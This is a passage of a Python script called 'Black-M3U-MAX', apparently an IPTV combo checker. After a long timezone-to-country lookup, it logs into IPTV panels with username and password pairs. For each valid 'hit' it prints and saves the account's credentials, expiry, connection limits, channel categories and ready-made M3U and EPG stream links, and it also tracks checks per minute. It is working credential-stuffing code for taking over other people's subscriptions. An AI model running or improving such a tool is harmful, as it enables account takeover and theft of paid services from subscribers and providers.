	timezone=timezone.replace('Pacific/Galapagos', 'Pacific Galápagos Islands Ecuador 🇪🇨')
	timezone=timezone.replace('Europe/Tallinn', 'Europe Tallinn Estonia 🇪🇪')
	timezone=timezone.replace('Africa/Cairo', 'Africa Cairo Egypt 🇪🇬')
	timezone=timezone.replace('Africa/El_Aaiun', 'Africa El Aaiun Western Sahara 🇪🇭')
	timezone=timezone.replace('Africa/Asmara', 'Africa Asmara Eritrea 🇪🇷')
	timezone=timezone.replace('Europe/Madrid', 'Europe Madrid Spain 🇪🇸 ')
	timezone=timezone.replace('Africa/Ceuta', 'Africa Ceuta Spain 🇪🇸 ')
	timezone=timezone.replace('Atlantic/Canary', 'Atlantic Canary Islands Spain 🇪🇸 ')
	timezone=timezone.replace('Africa/Addis_Ababa', 'Africa Addis Ababa Ethiopia 🇪🇹')
	timezone=timezone.replace('Europe/Helsinki', 'Europe Helsinki Finland 🇫🇮')
	timezone=timezone.replace('Pacific/Fiji', 'Pacific Fiji 🇫🇯')
	timezone=timezone.replace('Atlantic/Stanley', 'Atlantic Stanley Falkland Islands 🇫🇰')
	timezone=timezone.replace('Pacific/Chuuk', 'Pacific Chuuk Micronesia 🇫🇲')
	timezone=timezone.replace('Atlantic/Faroe', 'Atlantic Faroe Islands 🇫🇴')
	timezone=timezone.replace('Europe/Paris', 'Europe Paris France 🇫🇷')
	timezone=timezone.replace('Africa/Libreville', 'Africa Libreville Gabon 🇬🇦')
	timezone=timezone.replace('Europe/London', 'Europe London Great Britain 🇬🇧')
	timezone=timezone.replace('America/Grenada', 'America Grenada 🇬🇩')
	timezone=timezone.replace('Asia/Tbilisi', 'Asia Tbilisi Georgia 🇬🇪')
	timezone=timezone.replace('America/Cayenne', 'America Cayenne French Guiana 🇬🇫')
	timezone=timezone.replace('Europe/Guernsey', 'Europe Guernsey 🇬🇬')
	timezone=timezone.replace('Africa/Accra', 'Africa Accra Ghana 🇬🇭')
	timezone=timezone.replace('Europe/Gibraltar', 'Europe Gibraltar 🇬🇮')
	timezone=timezone.replace('America/Godthab', 'America Godthab Greenland 🇬🇱')
	timezone=timezone.replace('America/Danmarkshavn', 'America Danmarkshavn Greenland 🇬🇱')
	timezone=timezone.replace('America/Scoresbysund', 'America Scoresbysund Greenland 🇬🇱')
	timezone=timezone.replace('America/Thule', 'America Thule Greenland 🇬🇱')
	timezone=timezone.replace('Africa/Banjul', 'Africa Banjul Gambia 🇬🇲')
	timezone=timezone.replace('Africa/Conakry', 'Africa Conakry Guinea 🇬🇳')
	timezone=timezone.replace('America/Guadeloupe', 'America Guadeloupe 🇬🇵')
	timezone=timezone.replace('Africa/Malabo', 'Africa Malabo Equatorial Guinea 🇬🇶')
	timezone=timezone.replace('Europe/Athens', 'Europe Athens Greece 🇬🇷')
	timezone=timezone.replace('Atlantic/South_Georgia', 'Atlantic South Georgia and the South Sandwich Islands 🇬🇸')
	timezone=timezone.replace('America/Guatemala', 'America Guatemala 🇬🇹')
	timezone=timezone.replace('Pacific/Guam', 'Pacific Guam 🇬🇺')
	timezone=timezone.replace('Africa/Bissau', 'Africa Bissau Guinea-Bissau 🇬🇼')
	timezone=timezone.replace('America/Guyana', 'America Guyana 🇬🇾')
	timezone=timezone.replace('Asia/Hong_Kong', 'Asia Hong Kong 🇭🇰')
	timezone=timezone.replace('America/Tegucigalpa', 'America Tegucigalpa Honduras 🇭🇳')
	timezone=timezone.replace('Europe/Zagreb', 'Europe Zagreb Croatia 🇭🇷')
	timezone=timezone.replace('America/Port', 'America Port-au-Prince Haiti 🇭🇹')
	timezone=timezone.replace('Europe/Budapest', 'Europe Budapest Hungary 🇭🇺')
	timezone=timezone.replace('Asia/Jakarta', 'Asia Jakarta Indonesia 🇮🇩 ')
	timezone=timezone.replace('Asia/Pontianak', 'Asia Pontianak Indonesia 🇮🇩 ')
	timezone=timezone.replace('Asia/Makassar', 'Asia Makassar Indonesia 🇮🇩 ')
	timezone=timezone.replace('Asia/Jayapura', 'Asia Jayapura Indonesia 🇮🇩 ')
	timezone=timezone.replace('Europe/Dublin', 'Europe Dublin Ireland 🇮🇪')
	timezone=timezone.replace('Asia/Jerusalem', 'Asia Jerusalem Israel 🇮🇱')
	timezone=timezone.replace('Europe/Isle_of_Man', 'Europe Isle of Man 🇮🇲')
	timezone=timezone.replace('Asia/Kolkata', 'Asia Kolkata India 🇮🇳')
	timezone=timezone.replace('Indian/Chagos', 'Indian Chagos British Indian Ocean Territory 🇮🇴')
	timezone=timezone.replace('Asia/Baghdad', 'Asia Baghdad Iraq 🇮🇶')
	timezone=timezone.replace('Asia/Tehran', 'Asia Tehran Iran 🇮🇷')
	timezone=timezone.replace('Atlantic/Reykjavik', 'Atlantic Reykjavik Iceland 🇮🇸')
	timezone=timezone.replace('Europe/Rome', 'Europe Rome Italy 🇮🇹')
	timezone=timezone.replace('Europe/Jersey', 'Europe Jersey 🇯🇪')
	timezone=timezone.replace('America/Jamaica', 'America Jamaica 🇯🇲')
	timezone=timezone.replace('Asia/Amman', 'Asia Amman Jordan 🇯🇴')
	timezone=timezone.replace('Asia/Tokyo', 'Asia Tokyo Japan 🇯🇵')
	timezone=timezone.replace('Africa/Nairobi', 'Africa Nairobi Kenya 🇰🇪')
	timezone=timezone.replace('Asia/Bishkek', 'Asia Bishkek Kyrgyzstan 🇰🇬')
	timezone=timezone.replace('Asia/Phnom_Penh', 'Asia Phnom Penh Cambodia 🇰🇭')
	timezone=timezone.replace('Pacific/Tarawa', 'Pacific Tarawa Kiribati 🇰🇮')
	timezone=timezone.replace('Pacific/Enderbury', 'Pacific Enderbury Kiribati 🇰🇮')
	timezone=timezone.replace('Pacific/Kiritimati', 'Pacific Kiritimati Kiribati 🇰🇮')
	timezone=timezone.replace('Indian/Comoro', 'Indian Comoro Islands 🇰🇲')
	timezone=timezone.replace('America/St_Kitts', 'America Saint Kitts and Nevis 🇰🇳')
	timezone=timezone.replace('Asia/Pyongyang', 'Asia Pyongyang North Korea 🇰🇵')
	timezone=timezone.replace('Asia/Seoul', 'Asia Seoul South Korea 🇰🇷')
	timezone=timezone.replace('Asia/Kuwait', 'Asia Kuwait 🇰🇼')
	timezone=timezone.replace('America/Cayman', 'America Cayman Islands 🇰🇾')
	timezone=timezone.replace('Asia/Almaty', 'Asia Almaty Kazakhstan 🇰🇿 ')
	timezone=timezone.replace('Asia/Qyzylorda', 'Asia Qyzylorda Kazakhstan 🇰🇿 ')
	timezone=timezone.replace('Asia/Aqtobe', 'Asia Aqtobe Kazakhstan 🇰🇿 ')
	timezone=timezone.replace('Asia/Aqtau', 'Asia Aqtau Kazakhstan 🇰🇿 ')
	timezone=timezone.replace('Asia/Oral', 'Asia Oral Kazakhstan 🇰🇿 ')
	timezone=timezone.replace('Asia/Vientiane', 'Asia Vientiane Laos 🇱🇦')
	timezone=timezone.replace('Asia/Beirut', 'Asia Beirut Lebanon 🇱🇧')
	timezone=timezone.replace('America/St_Lucia', 'America Saint Lucia 🇱🇨')
	timezone=timezone.replace('Europe/Vaduz', 'Europe Vaduz Liechtenstein 🇱🇮')
	timezone=timezone.replace('Asia/Colombo', 'Asia Colombo Sri Lanka 🇱🇰')
	timezone=timezone.replace('Africa/Monrovia', 'Africa Monrovia Liberia 🇱🇷')
	timezone=timezone.replace('Africa/Maseru', 'Africa Maseru Lesotho 🇱🇸')
	timezone=timezone.replace('Europe/Vilnius', 'Europe Vilnius Lithuania 🇱🇹')
	timezone=timezone.replace('Europe/Luxembourg', 'Europe Luxembourg 🇱🇺')
	timezone=timezone.replace('Europe/Riga', 'Europe Riga Latvia 🇱🇻')
	timezone=timezone.replace('Africa/Tripoli', 'Africa Tripoli Libya 🇱🇾')
	timezone=timezone.replace('Africa/Casablanca', 'Africa Casablanca Morocco 🇲🇦')
	timezone=timezone.replace('Europe/Monaco', 'Europe Monaco 🇲🇨')
	timezone=timezone.replace('Europe/Chisinau', 'Europe Chisinau Moldova 🇲🇩')
	timezone=timezone.replace('Europe/Podgorica', 'Europe Podgorica Montenegro 🇲🇪')
	timezone=timezone.replace('America/Marigot', 'America Marigot Saint Martin 🇲🇫')
	timezone=timezone.replace('Indian/Antananarivo', 'Indian Antananarivo Madagascar 🇲🇬')
	timezone=timezone.replace('Pacific/Majuro', 'Pacific Majuro Marshall Islands 🇲🇭')
	timezone=timezone.replace('Pacific/Kwajalein', 'Pacific Kwajalein Marshall Islands 🇲🇭')
	timezone=timezone.replace('Europe/Skopje', 'Europe Skopje North Macedonia 🇲🇰')
	timezone=timezone.replace('Africa/Bamako', 'Africa Bamako Mali 🇲🇱')
	timezone=timezone.replace('Asia/Rangoon', 'Asia Rangoon Myanmar 🇲🇲')
	timezone=timezone.replace('Asia/Ulaanbaatar', 'Asia Ulaanbaatar Mongolia 🇲🇳')
	timezone=timezone.replace('Asia/Hovd', 'Asia Hovd Mongolia 🇲🇳')
	timezone=timezone.replace('Asia/Choibalsan', 'Asia Choibalsan Mongolia 🇲🇳')
	timezone=timezone.replace('Asia/Macau', 'Asia Macau 🇲🇴')
	timezone=timezone.replace('Pacific/Saipan', 'Pacific Saipan Northern Mariana Islands 🇲🇵')
	timezone=timezone.replace('America/Martinique', 'America Martinique 🇲🇶')
	timezone=timezone.replace('Africa/Nouakchott', 'Africa Nouakchott Mauritania 🇲🇷')
	timezone=timezone.replace('America/Montserrat', 'America Montserrat 🇲🇸')
	timezone=timezone.replace('Europe/Malta', 'Europe Malta 🇲🇹')
	timezone=timezone.replace('Indian/Mauritius', 'Indian Mauritius 🇲🇺')
	timezone=timezone.replace('Indian/Maldives', 'Indian Maldives 🇲🇻')
	timezone=timezone.replace('Africa/Blantyre', 'Africa Blantyre Malawi 🇲🇼')
	timezone=timezone.replace('America/Mexico_City', 'America Mexico City Mexico 🇲🇽')
	timezone=timezone.replace('America/Cancun', 'America Cancun Mexico 🇲🇽')
	timezone=timezone.replace('America/Merida', 'America Merida Mexico 🇲🇽')
	timezone=timezone.replace('America/Monterrey', 'America Monterrey Mexico 🇲🇽')
	timezone=timezone.replace('America/Matamoros', 'America Matamoros Mexico 🇲🇽')
	timezone=timezone.replace('America/Mazatlan', 'America Mazatlan Mexico 🇲🇽')
	timezone=timezone.replace('America/Chihuahua', 'America Chihuahua Mexico 🇲🇽')
	timezone=timezone.replace('America/Ojinaga', 'America Ojinaga Mexico 🇲🇽')
	timezone=timezone.replace('America/Hermosillo', 'America Hermosillo Mexico 🇲🇽')
	timezone=timezone.replace('America/Tijuana', 'America Tijuana Mexico 🇲🇽')
	timezone=timezone.replace('America/Santa_Isabel', 'America Santa Isabel Mexico 🇲🇽')
	timezone=timezone.replace('America/Bahia_Banderas', 'America Bahia Banderas Mexico 🇲🇽')
	timezone=timezone.replace('Asia/Kuala_Lumpur', 'Asia Kuala Lumpur Malaysia 🇲🇾')
	timezone=timezone.replace('Asia/Kuching', 'Asia Kuching Malaysia 🇲🇾')
	timezone=timezone.replace('Africa/Maputo', 'Africa Maputo Mozambique 🇲🇿')
	timezone=timezone.replace('Africa/Windhoek', 'Africa Windhoek Namibia 🇳🇦')
	timezone=timezone.replace('Pacific/Noumea', 'Pacific Noumea New Caledonia 🇳🇨')
	timezone=timezone.replace('Africa/Niamey', 'Africa Niamey Niger 🇳🇪')
	timezone=timezone.replace('Pacific/Norfolk', 'Pacific Norfolk Island 🇳🇫')
	timezone=timezone.replace('Africa/Lagos', 'Africa Lagos Nigeria 🇳🇬')
	timezone=timezone.replace('America/Managua', 'America Managua Nicaragua 🇳🇮')
	timezone=timezone.replace('Europe/Amsterdam', 'Europe Amsterdam Netherlands 🇳🇱')
	timezone=timezone.replace('Europe/Oslo', 'Europe Oslo Norway 🇳🇴')
	timezone=timezone.replace('Asia/Kathmandu', 'Asia Kathmandu Nepal 🇳🇵')
	timezone=timezone.replace('Pacific/Nauru', 'Pacific Nauru 🇳🇷')
	timezone=timezone.replace('Pacific/Niue', 'Pacific Niue 🇳🇺')
	timezone=timezone.replace('Pacific/Auckland', 'Pacific Auckland New Zealand 🇳🇿')
	timezone=timezone.replace('Pacific/Chatham', 'Pacific Chatham New Zealand 🇳🇿')
	timezone=timezone.replace('Asia/Muscat', 'Asia Muscat Oman 🇴🇲')
	timezone=timezone.replace('America/Panama', 'America Panama 🇵🇦')
	timezone=timezone.replace('America/Lima', 'America Lima 🇵🇪 Peru')
	timezone=timezone.replace('Pacific/Tahiti', 'Pacific Tahiti French Polynesia 🇵🇫 ')
	timezone=timezone.replace('Pacific/Marquesas', 'Pacific Marquesas French Polynesia 🇵🇫 ')
	timezone=timezone.replace('Pacific/Gambier', 'Pacific Gambier French Polynesia 🇵🇫 ')
	timezone=timezone.replace('Pacific/Port_Moresby', 'Pacific Port_Moresby Papua New Guinea 🇵🇬')
	timezone=timezone.replace('Asia/Manila', 'Asia Manila Philippines 🇵🇭')
	timezone=timezone.replace('Asia/Karachi', 'Asia Karachi Pakistan 🇵🇰')
	timezone=timezone.replace('Europe/Warsaw', 'Europe Warsaw Poland 🇵🇱')
	timezone=timezone.replace('America/Miquelon', 'America Saint Pierre and Miquelon 🇵🇲')
	timezone=timezone.replace('Pacific/Pitcairn', 'Pacific Pitcairn Islands 🇵🇳')	
	timezone=timezone.replace('America/Puerto_Rico', 'America Puerto Rico 🇵🇷')
	timezone=timezone.replace('Asia/Gaza', 'Asia Gaza Palastinian Territories 🇵🇸')
	timezone=timezone.replace('Asia/Hebron', 'Asia Hebron Palastinian Territories 🇵🇸')
	timezone=timezone.replace('Europe/Lisbon', 'Europe Lisbon Portugal 🇵🇹')
	timezone=timezone.replace('Atlantic/Madeira', 'Atlantic Madeira Portugal 🇵🇹')
	timezone=timezone.replace('Atlantic/Azores', 'Atlantic Azores Portugal 🇵🇹')
	timezone=timezone.replace('Pacific/Palau', 'Pacific Palau 🇵🇼')
	timezone=timezone.replace('America/Asuncion', 'America Asuncion Paraguay 🇵🇾')
	timezone=timezone.replace('Asia/Qatar', 'Asia Qatar 🇶🇦')
	timezone=timezone.replace('Indian/Reunion', 'Indian Réunion 🇷🇪')
	timezone=timezone.replace('Europe/Bucharest', 'Europe Bucharest Romania 🇷🇴')
	timezone=timezone.replace('Europe/Belgrade', 'Europe Belgrade Serbia 🇷🇸')
	timezone=timezone.replace('Europe/Kaliningrad', 'Europe Kaliningrad Russia 🇷🇺')
	timezone=timezone.replace('Europe/Moscow', 'Europe Moscow Russia 🇷🇺')
	timezone=timezone.replace('Europe/Volgograd', 'Europe Volgograd Russia 🇷🇺')
	timezone=timezone.replace('Europe/Samara', 'Europe Samara Russia 🇷🇺')	
	timezone=timezone.replace('Asia/Yekaterinburg', 'Asia Yekaterinburg Russia 🇷🇺')
	timezone=timezone.replace('Asia/Omsk', 'Asia Omsk Russia 🇷🇺')
	timezone=timezone.replace('Asia/Novosibirsk', 'Asia Novosibirsk Russia 🇷🇺')
	timezone=timezone.replace('Asia/Novokuznetsk', 'Asia Novokuznetsk Russia 🇷🇺')
	timezone=timezone.replace('Asia/Krasnoyarsk', 'Asia Krasnoyarsk Russia 🇷🇺')
	timezone=timezone.replace('Asia/Irkutsk', 'Asia Irkutsk Russia 🇷🇺')
	timezone=timezone.replace('Asia/Yakutsk', 'Asia Yakutsk Russia 🇷🇺')
	timezone=timezone.replace('Asia/Vladivostok', 'Asia Vladivostok Russia 🇷🇺')
	timezone=timezone.replace('Asia/Sakhalin', 'Asia Sakhalin Russia 🇷🇺')
	timezone=timezone.replace('Asia/Magadan', 'Asia Magadan Russia 🇷🇺')
	timezone=timezone.replace('Asia/Kamchatka', 'Asia Kamchatka Russia 🇷🇺')
	timezone=timezone.replace('Asia/Anadyr', 'Asia Anadyr Russia 🇷🇺')
	timezone=timezone.replace('Africa/Kigali', 'Africa Kigali Rwanda 🇷🇼')
	timezone=timezone.replace('Asia/Riyadh', 'Asia Riyadh Saudi Arabia 🇸🇦')
	timezone=timezone.replace('Pacific/Guadalcanal', 'Pacific Guadalcanal Solomon Islands 🇸🇧')
	timezone=timezone.replace('Indian/Mahe', 'Indian Mahe Seychelles 🇸🇨')	
	timezone=timezone.replace('Africa/Khartoum', 'Africa Khartoum Sudan 🇸🇩')
	timezone=timezone.replace('Europe/Stockholm', 'Europe Stockholm Sweden 🇸🇪')
	timezone=timezone.replace('Asia/Singapore', 'Asia Singapore 🇸🇬')
	timezone=timezone.replace('Atlantic/St_Helena', 'Atlantic Saint Helena 🇸🇭')
	timezone=timezone.replace('Europe/Ljubljana', 'Europe Ljubljana Slovenia 🇸🇮')
	timezone=timezone.replace('Arctic/Longyearbyen', 'Arctic Longyearbyen Svalbard and Jan Mayen 🇸🇯')
	timezone=timezone.replace('Europe/Bratislava', 'Europe Bratislava Slovakia 🇸🇰')
	timezone=timezone.replace('Africa/Freetown', 'Africa Freetown Sierra Leone 🇸🇱')
	timezone=timezone.replace('Europe/San_Marino', 'Europe San Marino 🇸🇲')
	timezone=timezone.replace('Africa/Dakar', 'Africa Dakar Senegal 🇸🇳')
	timezone=timezone.replace('Africa/Mogadishu', 'Africa Mogadishu Somalia 🇸🇴')
	timezone=timezone.replace('America/Paramaribo', 'America Paramaribo Suriname 🇸🇷')
	timezone=timezone.replace('Africa/Juba', 'Africa Juba South Sudan 🇸🇸')
	timezone=timezone.replace('Africa/Sao_Tome', 'Africa São Tomé and Príncipe 🇸🇹')
	timezone=timezone.replace('America/El_Salvador', 'America El Salvador 🇸🇻')
	timezone=timezone.replace('America/Lower_Princes', 'America Lower Princes Sint Maarten 🇸🇽')	
	timezone=timezone.replace('Asia/Damascus', 'Asia Damascus Syria 🇸🇾')
	timezone=timezone.replace('Africa/Mbabane', 'Africa Mbabane Swaziland 🇸🇿')
	timezone=timezone.replace('America/Grand_Turk', 'America Grand Turk Turks and Caicos Islands 🇹🇨')
	timezone=timezone.replace('Africa/Ndjamena', 'Africa Ndjamena Chad 🇹🇩')
	timezone=timezone.replace('Indian/Kerguelen', 'Indian Kerguelen French Southern Territories 🇹🇫')
	timezone=timezone.replace('Africa/Lome', 'Africa Lome Togo 🇹🇬')
	timezone=timezone.replace('Asia/Bangkok', 'Asia Bangkok Thailand 🇹🇭')
	timezone=timezone.replace('Asia/Dushanbe', 'Asia Dushanbe Tajikistan 🇹🇯')
	timezone=timezone.replace('Pacific/Fakaofo', 'Pacific Fakaofo Tokelau 🇹🇰')
	timezone=timezone.replace('Asia/Dili', 'Asia Dili Timor-Leste 🇹🇱')
	timezone=timezone.replace('Asia/Ashgabat', 'Asia Ashgabat Turkmenistan 🇹🇲')
	timezone=timezone.replace('Africa/Tunis', 'Africa Tunis Tunisia 🇹🇳')
	timezone=timezone.replace('Pacific/Tongatapu', 'Pacific Tongatapu Tonga 🇹🇴')
	timezone=timezone.replace('Europe/Istanbul', 'Europe Istanbul Turkey 🇹🇷')
	timezone=timezone.replace('America/Port_of_Spain', 'America Port of Spain Trinidad and Tobago 🇹🇹')
	timezone=timezone.replace('Pacific/Funafuti', 'Pacific Funafuti Tuvalu 🇹🇻')
	timezone=timezone.replace('Asia/Taipei', 'Asia Taipei Taiwan 🇹🇼')
	timezone=timezone.replace('Africa/Dar_es_Salaam', 'Africa Dar es Salaam Tanzania 🇹🇿')
	timezone=timezone.replace('Europe/Kiev', 'Europe Kiev Ukraine 🇺🇦')
	timezone=timezone.replace('Europe/Uzhgorod', 'Europe Uzhgorod Ukraine 🇺🇦')
	timezone=timezone.replace('Europe/Zaporozhye', 'Europe Zaporozhye Ukraine 🇺🇦')
	timezone=timezone.replace('Europe/Simferopol', 'Europe Simferopol Ukraine 🇺🇦')
	timezone=timezone.replace('Africa/Kampala', 'Africa Kampala Uganda 🇺🇬')
	timezone=timezone.replace('Pacific/Johnston', 'Pacific Johnston USA 🇺🇸')
	timezone=timezone.replace('Pacific/Midway', 'Pacific Midway USA 🇺🇸')
	timezone=timezone.replace('Pacific/Wake', 'Pacific Wake USA 🇺🇸')	
	timezone=timezone.replace('America/New_York', 'America New York USA 🇺🇸')
	timezone=timezone.replace('America/Detroit', 'America Detroit USA 🇺🇸')
	timezone=timezone.replace('America/Kentucky/Louisville', 'America Kentucky Louisville USA 🇺🇸')
	timezone=timezone.replace('America/Kentucky/Monticello', 'America Kentucky Monticello USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Indianapolis', 'America Indiana Indianapolis USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Vincennes', 'America Indiana Vincennes USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Winamac', 'America Indiana Winamac USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Marengo', 'America Indiana Marengo USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Petersburg', 'America Indiana Petersburg USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Vevay', 'America Indiana Vevay USA 🇺🇸')
	timezone=timezone.replace('America/Chicago', 'America Chicago USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Tell_City', 'America Indiana Tell City USA 🇺🇸')
	timezone=timezone.replace('America/Indiana/Knox', 'America Indiana/Knox USA 🇺🇸')
	timezone=timezone.replace('America/Menominee', 'America Menominee USA 🇺🇸')
	timezone=timezone.replace('America/North_Dakota/Center', 'America North Dakota Center USA 🇺🇸')
	timezone=timezone.replace('America/North_Dakota/New_Salem', 'America North Dakota New Salem USA 🇺🇸')	
	timezone=timezone.replace('America/North_Dakota/Beulah', 'America North Dakota Beulah USA 🇺🇸')
	timezone=timezone.replace('America/Denver', 'America Denver USA 🇺🇸')
	timezone=timezone.replace('America/Boise', 'America Boise USA 🇺🇸')
	timezone=timezone.replace('America/Shiprock', 'America Shiprock USA 🇺🇸')
	timezone=timezone.replace('America/Phoenix', 'America Phoenix USA 🇺🇸')
	timezone=timezone.replace('America/Los_Angeles', 'America Los Angeles USA 🇺🇸')
	timezone=timezone.replace('America/Anchorage', 'America Anchorage USA 🇺🇸')
	timezone=timezone.replace('America/Juneau', 'America Juneau USA 🇺🇸')
	timezone=timezone.replace('America/Sitka', 'America Sitka USA 🇺🇸')
	timezone=timezone.replace('America/Yakutat', 'America Yakutat USA 🇺🇸')	
	timezone=timezone.replace('America/Nome', 'America Nome USA 🇺🇸')
	timezone=timezone.replace('America/Adak', 'America Adak USA 🇺🇸')
	timezone=timezone.replace('America/Metlakatla', 'America Metlakatla USA 🇺🇸')
	timezone=timezone.replace('Pacific/Honolulu', 'Pacific Honolulu USA 🇺🇸')
	timezone=timezone.replace('America/Montevideo', 'America Montevideo Uruguay 🇺🇾')
	timezone=timezone.replace('Asia/Samarkand', 'Asia Samarkand Uzbekistan 🇺🇿 ')
	timezone=timezone.replace('Asia/Tashkent', 'Asia Tashkent Uzbekistan 🇺🇿 ')
	timezone=timezone.replace('Europe/Vatican', 'Europe Vatican City State 🇻🇦')
	timezone=timezone.replace('America/St_Vincent', 'America Saint Vincent and the Grenadines 🇻🇨')
	timezone=timezone.replace('America/Caracas', 'America Caracas Venezuela 🇻🇪')
	timezone=timezone.replace('America/Tortola', 'America Tortola British Virgin Islands 🇻🇬')
	timezone=timezone.replace('America/St_Thomas', 'America Saint Thomas US Virgin Islands 🇻🇮')
	timezone=timezone.replace('Asia/Ho_Chi_Minh', 'Asia Ho Chi Minh Vietnam 🇻🇳')
	timezone=timezone.replace('Pacific/Efate', 'Pacific Efate Vanuatu 🇻🇺')
	timezone=timezone.replace('Pacific/Wallis', 'Pacific Wallis and Futuna 🇼🇫')
	timezone=timezone.replace('Pacific/Apia', 'Pacific Apia Samoa 🇼🇸')
	timezone=timezone.replace('Asia/Aden', 'Asia Aden Yemen 🇾🇪')
	timezone=timezone.replace('Indian/Mayotte', 'Indian Mayotte 🇾🇹')
	timezone=timezone.replace('Africa/Johannesburg', 'Africa Johannesburg South Africa 🇿🇦')
	timezone=timezone.replace('Africa/Lusaka', 'Africa Lusaka Zambia 🇿🇲')
	timezone=timezone.replace('Africa/Harare', 'Africa Harare Zimbabwe 🇿🇼')
	realm=veri.split('url":')[1].split(',')[0].replace('"',"")
	port=veri.split('port":')[1].split(',')[0].replace('"',"")
	user=veri.split('username":')[1].split(',')[0].replace('"',"")
	passw=veri.split('password":')[1].split(',')[0].replace('"',"")
	status=veri.split('status":')[1].split(',')[0].replace('"',"")
	message=veri.split('message":"')[1].split(',')[0].replace('"','')
	message=str(message.encode('utf-8').decode("unicode-escape")).replace('\/','/')
	exp=veri.split('exp_date":')[1].split(',')[0].replace('"',"")
	if exp=="null":
		exp="Unlimited"
	else:
		exp=(datetime.datetime.fromtimestamp(int(exp)).strftime('%Y-%m-%d %H:%M:%S'))
	exp=exp
	if message=="":
		message="No Messages..."
	
	katelinkC="http://"+panel+"/player_api.php?username="+user+"&password="+pas+"&action=get_live_categories"
	if kanall=='1' or kanall=='2':
		try:
			res=ses.get(katelinkC,headers=HEADERd, verify=False)
			veri=""
		except:pass
		veri=str(res.text)
		kate1=""
		try:
			for i in veri.split('category_name":"'):
				kate1=kate1+" ➢ "+str((i.split('"')[0]).encode('utf-8').decode("unicode-escape")).replace('\/','/')
				kate1=kate1.replace(" ➢ [{ ➢ ", "")
				kate1=kate1.replace(" ➢ []", "Keine Kategorien")
		except:pass

	katelinkF="http://"+panel+"/player_api.php?username="+user+"&password="+pas+"&action=get_vod_categories"
	if kanall=='2':
		try:
			res=ses.get(katelinkF,headers=HEADERd, verify=False)
			veri=""
		except:pass
		veri=str(res.text)
		kate2=""
		try:
			for i in veri.split('category_name":"'):
				kate2=kate2+"✨"+str((i.split('"')[0]).encode('utf-8').decode("unicode-escape")).replace('\/','/')
				kate2=kate2.replace("✨[{✨", "")
				kate2=kate2.replace("✨[]", "Keine Kategorien")
		except:pass

	katelinkS="http://"+panel+"/player_api.php?username="+user+"&password="+pas+"&action=get_series_categories"
	if kanall=='2':
		try:
			res=ses.get(katelinkS,headers=HEADERd, verify=False)
			veri=""
		except:pass
		veri=str(res.text)
		kate3=""
		try:
			for i in veri.split('category_name":"'):
				kate3=kate3+"⚡"+str((i.split('"')[0]).encode('utf-8').decode("unicode-escape")).replace('\/','/')
				kate3=kate3.replace("⚡[{⚡", "")
				kate3=kate3.replace("⚡[]", "Keine Kategorien")
		except:pass

	url1="http://"+panel+"/player_api.php?username="+user+"&password="+pas+"&action=get_live_streams"
	try:
		res = ses.get(url1, headers=HEADERd, timeout=15, verify=False)
		veri=str(res.text)
		kanalsayisi=""
		if 'stream_id' in veri:
			kanalsayisi=str(veri.count("stream_id"))
			
			url2="http://"+panel+"/player_api.php?username="+user+"&password="+pas+"&action=get_vod_streams"
			res = ses.get(url2, headers=HEADERd, timeout=15, verify=False)
			veri=str(res.text)
			filmsayisi=str(veri.count("stream_id"))
			
			url3="http://"+panel+"/player_api.php?username="+user+"&password="+pas+"&action=get_series"
			res = ses.get(url3, headers=HEADERd, timeout=15, verify=False)
			veri=str(res.text)
			dizisayisi=str(veri.count("series_id"))
	except:pass

	if status == 'Active':
		status = '??𝗖𝗧𝗜𝗩𝗘'		
						
	m3ulink = "http://"+realm+"/get.php?username="+user+"&password="+pas+"&type=m3u_plus"
	m3ulink2 = "http://"+panel+"/get.php?username="+user+"&password="+pas+"&type=m3u_plus&output=m3u8"
	EPGlink = "http://"+realm+"/xmltv.php?username="+user+"&password="+pas
	sayi = ""
	mt = (f"""
┌─────𝐀𝐋𝐄𝐒𝐒 Black-M3U-MAX───────
│ Servidor ➢ http://{portal}
│ Real ➢ http://{realm}
│ Puerto➢ {port}
│ Usuario ➢ {user}
│ Contraseña ➢ {passw}
│ Vence ➢ {exp}
│ Cuentas Activas ➢ Act‣{acon} ⁃ Max‣{mcon}
│ Estado ➢ {status}
│ Hits  {nick}
│ 𝐀𝐋𝐄𝐒𝐒-Black-M3U-MAX
│ 
└──────────────────────────""")
	if not kanalsayisi == "":
		sayi = (f"""
┌─────────────M3U──────────
 M3U Link1 ➢ {m3ulink2}

 M3U Link2 ➢ {m3ulink}

 EPG Link ➢ {EPGlink}

└──────────────────────────""")
	imzak=""
	if kanall=="1" or kanall=="2":
		imzak = (f"""
┌──────────────────────────
│ Message ➢ {message}
│ Zona Horaria ➢ {timezone}
└──────────────────────────

┌─────media-Info─────────
│ All channels ➢ [{kanalsayisi}]
│ All movies ➢ [{filmsayisi}]
│ All series ➢ [{dizisayisi}]
└──────────────────────────

┌─────────LIVE-TV──────────
│
{kate1} #LIVE
""")
	imzak2=""
	if kanall=="2":
		imzak2 = (f"""
┌───Video on Demand────────
│ 
{kate2} #VOD
┌───Serien─────────────────
│   
{kate3} #SERIES
""")
	extra = (f"""
	 Scanning Info
	 Hits {nick}
	 Hora del Hit:  """+str(time.strftime("%H:%M %d.%m.%Y"))+"""
	 Edit By Mr.Black
	""")
	yaz(mt + sayi + imzak + imzak2 + extra + '\n')
	print(mt + sayi + imzak + imzak2 + extra)
	hitz = hitz + 1
	if hitz >= hit:
		hitr = f''

	status_code=""
	color=""
	cpm = 0
	hitr = f''
def echox(user,pas,bot,combosay,oran,hit,status_code):
	global cpm,color
	cpmx=(time.time()-cpm)
	cpmx=(round(60/cpmx))
	if str(cpmx)=="0":
		cpm=cpm
	else:
		cpm=cpmx
	time_ = time.localtime()
	current_time = time.strftime('%H:%M:%S', time_)



	colors = [90, 91, 92, 93, 94, 95, 96, 97]
	color_code = colors[int(time.time()) % len(colors)]
	text ="Black-M3U-MAX by ALESS  "
	


	
	echo = (f"""
\033[1;32m.                                                                                                              \033[0m
\033[1;32m\033[0m\033[1;33m  
                                                                           \033[0m
░██▄░█▒░▒▄▀▄░▄▀▀░█▄▀░░░█▄▒▄█░▀██░█▒█
▒█▄█▒█▄▄░█▀█░▀▄▄░█▒█▒░░█▒▀▒█░▄▄█░▀▄█
 \33[1;96m
           ▬▬▬.◙.▬▬▬     
